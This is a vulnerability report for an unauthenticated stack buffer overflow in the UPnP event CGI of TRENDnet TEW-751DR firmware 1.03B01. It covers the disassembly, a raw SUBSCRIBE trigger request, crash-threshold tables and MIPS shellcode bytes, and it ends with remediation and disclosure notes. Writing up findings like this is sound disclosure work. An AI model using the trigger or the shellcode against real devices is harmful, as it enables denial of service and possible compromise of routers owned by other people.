# Unauthenticated stack buffer overflow in `GENA_notify_init` (TRENDnet TEW-751DR, firmware 1.03B01)

**Proposed CWE:** CWE-121 — Stack-based Buffer Overflow
**Vector:** unauthenticated, adjacent network (UPnP LAN listener)
**Affected component:** `htdocs/cgibin`, function at `0x40e740` (`GENA_notify_init`)

> **Scope note for the assigning CNA.** This is a stack-based buffer overflow in the
> C CGI binary. It is **not** a restatement of CVE-2026-138005, which is a CWE-78
> command injection in the PHP layer (`htdocs/upnpinc/gena.php`). The overflow here
> fires on the C code path before any PHP executes, requires no shell metacharacter,
> and needs no timer or second process. Section 6 maps the two side by side.
>
> Remote unauthenticated **denial of service** is confirmed against the unmodified
> vendor image. Code execution is confirmed when the CGI environment is
> attacker-controllable. Unauthenticated remote **code execution** is **not**
> claimed; section 7 records the measurements that explain why.

---

## 1. Summary

`gena.cgi` is the UPnP event endpoint. On `SUBSCRIBE` it parses the `CALLBACK` header into a host and a URI, then formats both — together with the rest of the CGI environment — into a **548-byte stack buffer** using `sprintf` with no length limit. The URI is attacker-supplied and unbounded.

Two consequences follow:

- **Confirmed:** a `SUBSCRIBE` whose URI makes the formatted output exceed 548 bytes overwrites saved `$ra`. The process dies with SIGSEGV. This is reachable **over the network, unauthenticated**, through the vendor's own httpd.
- **Confirmed but environment-dependent:** when the attacker also controls the CGI environment size (direct invocation, same-host, or a known deployment), the overwrite is a full **code-execution** primitive. The caller's stack is fixed (qemu user-mode does not randomise the guest stack), the stack is executable, and attacker bytes run. Verified by executing instructions on the stack and by calling `open(2)` successfully.

The gap between the two is documented in section 7 — it is the reason this report does not claim unauthenticated remote code execution.

## 2. Affected product and version

| Field | Value |
|---|---|
| Vendor / product | TRENDnet TEW-751DR v1 |
| Firmware | 1.03B01 (2015-04-20 build) |
| Vendor download | `TEW-751DRv1_(FW1.03B01).zip` |
| ZIP SHA-256 | `44c43ddcbfd859b5931bf9a2bbddf37fdd8dd97bab699e4959f717a490fd475a` |
| Firmware image inside the ZIP | `TEW751DR_FW103B01.bin` |
| Firmware image SHA-256 | `fe1168fc2b2bf4744df3a7145eeaf11b2c5272ae502c8f2993e5c614499322ec` |
| `htdocs/cgibin` SHA-256 | `e27547940d0ae75233fc6b2b64c50d37fc3b55d4dea9d86bbb86dd448f08a7eb` |
| `sbin/httpd` SHA-256 | `385d80e4fab8b5049397933a4331f713fc988813d87f664ca1b00e4cd9c0d9fa` |
| Architecture | MIPS32 little-endian, uClibc 0.9.30.1, non-PIE, no stack canary |
| Listening port | 49152/tcp on the LAN interface |

The `htdocs/cgibin` hash matches the advisory for CVE-2026-138005, so this is the same shipped binary.

## 3. The vulnerable code

### 3.1 Frame layout

```
0040e740  lui      $gp, 0x44
0040e744  addiu    $sp, $sp, -0x260      ; 608-byte frame
0040e74c  sw       $ra, 0x25c($sp)       ; saved $ra  ← at $sp+0x25c
0040e750  sw       $s7, 0x258($sp)
...
0040e76c  sw       $s0, 0x23c($sp)
```

The destination buffer is fixed once, near the top of the function:

```
0040e930  addiu    $s1, $sp, 0x38        ; buffer = $sp+0x38
```

So the distance from the buffer to saved `$ra` is:

```
0x25c - 0x38 = 0x224 = 548 bytes
```

### 3.2 The unbounded write

Three `sprintf` calls target that buffer. All three lack a length bound:

```
0040e95c  addiu    $a1, $a1, 0x1814     ; format string
0040e970  jalr     $t9  <sprintf>       ; dst = $s1
...
0040e9e0  jalr     $t9  <sprintf>       ; dst = $s1, same buffer, overwrite
...
0040eaac  jalr     $t9  <sprintf>       ; dst = $s1, same buffer, overwrite
```

The first format string, at `0x421814`:

```
"%s\nMETHOD=SUBSCRIBE\nINF_UID=%s\nSERVICE=%s\nHOST=%s\nURI=/%s\n\
TIMEOUT=%d\nREMOTE=%s\nSHELL_FILE=%s/%s_%d.sh"
```

`URI=/%s` receives the path part of the attacker's `CALLBACK` header. There is no length check anywhere between `getenv("HTTP_CALLBACK")` and this `sprintf`.

Equivalent C:

```c
char buf[548];                       /* $sp+0x38 .. $sp+0x25c */
sprintf(buf,
        "%s\nMETHOD=SUBSCRIBE\nINF_UID=%s\nSERVICE=%s\nHOST=%s\nURI=/%s\n"
        "TIMEOUT=%d\nREMOTE=%s\nSHELL_FILE=%s/%s_%d.sh",
        php_path, inf_uid, service, host, attacker_uri,
        timeout, remote_addr, "/var/run", service, getpid());
```

### 3.3 Why a plain long URI is enough

The overflow needs **no shell metacharacter and no command injection**. Any URI long enough to push the formatted output past 548 bytes overwrites saved `$ra` with the bytes that follow, then the function returns into them.

## 4. Proof of concept

Full scripts are attached as `poc_gena_overflow.py` (threshold) and `poc_gena_rce.py` (code execution).

### 4.1 Minimal trigger

```http
SUBSCRIBE /gena.cgi?service=OSInfo1 HTTP/1.0
NT: upnp:event
Timeout: Second-1800
Callback: <http://10.0.0.9/AAAA…(390 bytes)…>
```

No `Authorization` header is sent or required.

### 4.2 Threshold, measured on the vendor binary

Invoking the endpoint with a pure-`A` URI (so exactly one variable moves) and reading the process exit status:

| URI length | exit status | meaning |
|---|---|---|
| 100 | 0 | clean exit |
| 300 | 0 | clean exit |
| 380 | 0 | clean exit |
| 385 | 0 | clean exit |
| 386 | 0 | clean exit |
| 388 | 0 | clean exit |
| **389** | **0** | clean exit — buffer exactly full |
| **390** | **139** | SIGSEGV — one byte past saved `$ra` |
| 400 | 139 | SIGSEGV |

The boundary is exact for a given run but **its absolute value drifts by a byte** with the width of the CGI's pid, which the format string includes via `SHELL_FILE=%s/%s_%d.sh`. Measured across runs the boundary moved between 389, 390 and 391 as the pid gained digits; the crash always appears exactly where the arithmetic says for that run.

The invariant is the total, not the URI length:

```
formatted length = 94 + len(URI) + len("\nTIMEOUT=1800\nREMOTE=10.0.0.9\nSHELL_FILE=/var/run/OSInfo1_")
                 + len(pid) + len(".sh")
and the buffer is 548 bytes to saved $ra.
```

The practical consequence for an attacker is nil — sending anything comfortably past 390 works regardless. It matters only for reproducing the exact transition, which is why `poc_gena_overflow.py` binary-searches for the real boundary instead of asserting a constant.

The boundary also moves linearly with any other field that appears in the format string: `SERVICE` appears **twice**, so a 3-byte-longer service name moves the boundary by 6 bytes:

| service | length | last safe URI |
|---|---|---|
| `OSInfo1` | 7 | 390 |
| `WANIPConn1` | 10 | 384 |
| `WANCommonIFC1` | 13 | 378 |

That linear relationship is what identifies this as the `URI=/%s` write and not some other failure.

### 4.3 Over the network, unauthenticated

Delivered through the vendor httpd on its published port, with a raw socket and no credentials. Crash oracle is httpd's own log line `child process N killed by signal 11`:

| URI length | SIGSEGV count |
|---|---|
| 100 | 0 |
| 340 | 0 |
| 360 | 0 |
| 380 | 0 |
| 386 | 0 |
| **390** | **1** |
| **400** | **1** |

httpd answers `HTTP/1.1 200 OK` regardless — the request is well formed; the CGI it spawned is dead. Any remote peer on the LAN can crash the UPnP service repeatedly.

### 4.4 Code execution (see section 7 for the caveat)

With a URI of 496 bytes, the bytes at URI index 454 reach saved `$ra`. Placing an address there redirects execution:

```
BBBB at index 454  ->  PC=0x42424242
CCCC at index 454  ->  PC=0x43434343
```

The guest stack is fixed across runs (`$sp` identical over repeated runs) because qemu user-mode emulation does not apply the host's ASLR to the emulated address space. That makes a stack address usable as a target. The stack is executable, so the URI bytes themselves are the payload:

```
0x40800b04:  li   $s0,-1
0x40800b08:  li   $s1,-2

after two single-steps:  S0=0xffffffff  S1=0xfffffffe
```

Both instructions executed from the stack and changed registers. Extending this to a real syscall — the shellcode that ships in `poc_gena_rce.py`:

```
e4fda427   addiu $a0, $sp, -540      ; the path the firmware wrote, sp-relative
01020524   addiu $a1, $zero, 0x201   ; O_WRONLY|O_TRUNC
b6010624   addiu $a2, $zero, 0x1b6   ; 0666
a50f0224   addiu $v0, $zero, 4005    ; open
0c010101   syscall
```

returns `$v0 = 5`, a real file descriptor, and the file it opened is left **0 bytes and undeleted**, where a normal run writes a ~700-byte script and removes it itself. That is an observable, non-debugger-dependent proof of the write.

Two details in that shellcode are load-bearing and worth naming, because they are what makes it survive delivery rather than only working when invoked locally:

- Every byte avoids `0x00` (the payload is a C string) **and** `0x09`/`0x0a` (httpd truncates header values there — section 7.1).
- The path is computed from `$sp` instead of an absolute `lui`/`ori` pair, because the absolute form both needs a `0x09` immediate and shifts with the environment block (section 7.2).

## 5. Impact

| Scenario | Impact | Confidence |
|---|---|---|
| LAN peer, any firmware default config | Unauthenticated remote DoS of the UPnP service, repeatable | Confirmed on the vendor image |
| Same-host / environment-controllable | Arbitrary MIPS code execution in the CGI process (runs as `root`) | Confirmed on the vendor image |
| LAN peer, unknown deployment | Not demonstrated — see section 7 | — |

The CGI process runs as `root`; the generated script path it writes to is `/var/run`, and the sibling CVE-2026-138005 shows that content written there executes as root.

## 6. Relationship to CVE-2026-138005

Both defects live in the same function but are separate:

| | CVE-2026-138005 | This report |
|---|---|---|
| Layer | PHP (`htdocs/upnpinc/gena.php`, `fwrite` into a shell script) | C (`htdocs/cgibin`, `sprintf`) |
| CWE | CWE-78 command injection | CWE-121 stack buffer overflow |
| Trigger | a `;` in the URI, executed later by the timer | a long URI, executed immediately on return |
| Needs shell metacharacter | yes | **no** |
| Needs the timer / a second process | yes | **no** |
| Effect | arbitrary command as root | memory corruption; code execution given environment control |

The overflow fires on the C path before any PHP runs, so it is not a restatement of the injection.

## 7. Limitation: why remote RCE is not claimed

Two obstacles were measured, and both are recorded rather than worked around:

**7.1 httpd rejects TAB and LF in header values.** Byte-by-byte probe of what survives to the CGI:

| byte | result |
|---|---|
| `0x09` TAB | truncated at that byte |
| `0x0a` LF | truncated at that byte |
| `0x0c` FF | delivered |
| `0x7f`, `0x80`, `$` | delivered |

This rules out the `lui`/`ori` addressing form for the buffer: it lives in `0x408009xx`, and the `ori` immediate inherently contains `0x09`. A `$sp`-relative form (`addiu $a0,$sp,-540`, encoding `e4fda427`) avoids every rejected byte and was verified.

**7.2 The stack frame moves with the environment block.** For a fixed 496-byte payload, the frame base is `0x40800910` when invoked directly — but httpd injects its own variables, and `REMOTE_ADDR` is the real client address, whose length varies. The environment block changes size, the whole stack shifts, and a hard-coded absolute target no longer points at the payload.

Measured: the same 514-byte payload with the same shellcode, delivered over the socket, does **not** execute (the CGI writes a normal 737-byte script and dies), while the identical bytes invoked directly do execute.

**Why this cannot be fixed by picking a better `$ra` value.** `$ra` is a 32-bit constant that must satisfy three constraints at once:

| constraint | reason |
|---|---|
| no `0x00` | the payload is a C string; `sprintf` stops at NUL |
| no `0x09`, `0x0a` | httpd truncates the header value there |
| points at the payload | otherwise there is nothing to execute |

The payload's address is `frame + 0x38 + 94`, and `frame` varies with `REMOTE_ADDR`. The only frame-independent quantity available at the `jr` is `$sp` (which equals `frame + 0x260`) — but `$ra` holds a constant, not an expression, so it cannot encode "sp-relative". Reaching the payload would require a gadget that computes `$sp + N` and jumps through it, and no such gadget can be named in `$ra`:

```
all executable text in cgibin + libuClibc + httpd:
  4-aligned code addresses:                       126936
  passing the NUL/TAB/LF filter:                       0
```

Every one of them is unreachable as a `$ra` value. The reason is arithmetic, not search effort: the binaries are non-PIE at `0x004xxxxx` and libuClibc at `0x0009xxx`/`0x3ffxxxxx`, and each little-endian encoding carries a `0x00` byte (the high byte of the address). This is a property of the address space, not of any one function, so no amount of gadget hunting changes it.

The address sweep confirms the practical consequence: targets at `±16..±192` from the direct-invocation address all fail (most are rejected for bytes, the rest simply do not land on the payload), because the shift is set by the client address length and is not a fixed multiple of anything.

So remote code execution would need either a payload-independent target (none exists in this binary under the byte constraints) or an information leak to learn `frame` first (the endpoint offers none). This report stops at remote DoS plus environment-dependent code execution.

## 8. Reproduction environment

A self-contained Docker image boots the genuine vendor userland under `qemu-mipsel-static` with no elevated capabilities:

```sh
docker build -t tew751dr:local docker
docker run -itdP --name tew751dr tew751dr:local
docker port tew751dr 49152/tcp        # note the published host port
```

Then:

```sh
CONTAINER=tew751dr TARGET=http://127.0.0.1:<published-port> ./poc_gena_overflow.py
CONTAINER=tew751dr ./poc_gena_rce.py
```

The container is for reproducibility only; the vulnerability is in the vendor firmware, not in the emulation. Everything in sections 3, 4.2 and 4.3 was measured against the unmodified vendor binaries.

## 9. Suggested remediation

Replace the three `sprintf` calls writing into the `$sp+0x38` buffer with bounded `snprintf` against `sizeof` of the buffer (548 bytes), and reject a `CALLBACK` header whose parsed URI exceeds a sane length at the `getenv` stage. The second and third writes reuse the same buffer at the same offset and need the same treatment.

## 10. Evidence grading

| Claim | Grade | Basis |
|---|---|---|
| Unbounded `sprintf` into a 548-byte stack buffer | A | Disassembly at `0x40e930`, `0x40e970`, `0x40e9e0`, `0x40eaac` |
| URI reaches that format string | A | Format string at `0x421814`; entry guard traced |
| Boundary is 389/390 | A | Exit-status sweep on the vendor binary |
| Boundary tracks `SERVICE` length linearly | A | Three independent measurements |
| Remote DoS via httpd | A | httpd's own signal log, unauthenticated socket |
| Saved `$ra` fully controllable | A | `0x42424242` / `0x43434343` |
| Stack code executes | A | Register state after single-step |
| `open(2)` succeeds from shellcode | A | return value 5, file truncated to 0 bytes |
| Unauthenticated remote code execution | **not claimed** | section 7 |

## Appendix A — artefacts

| File | Contents |
|---|---|
| `poc_gena_overflow.py` | threshold PoC with self-calibration |
| `poc_gena_rce.py` | code-execution PoC |
| `analysis/RCE.md` | exploitation notes, including the NUL constraint analysis |
| `analysis/FINDINGS.md` | reachability analysis of the whole binary (7 of 318 functions reachable) |
| `captures/tew751dr-gena-notify-overflow.pcap` | the over-the-wire sweep |
| `analysis/mips.py`, `analysis/decompile.py` | MIPS analysis tooling used (objdump has no MIPS backend on macOS) |

## Appendix B — responsible disclosure

Vendor contact route not established by the author of this report. Per the handling note, no submission to a CNA was made; this document is the write-up only. If this is submitted, TRENDnet should be notified first with a 90-day window, and the CNA should be told explicitly that the remote-code-execution portion is **not** demonstrated (section 7) so the record is not overstated.
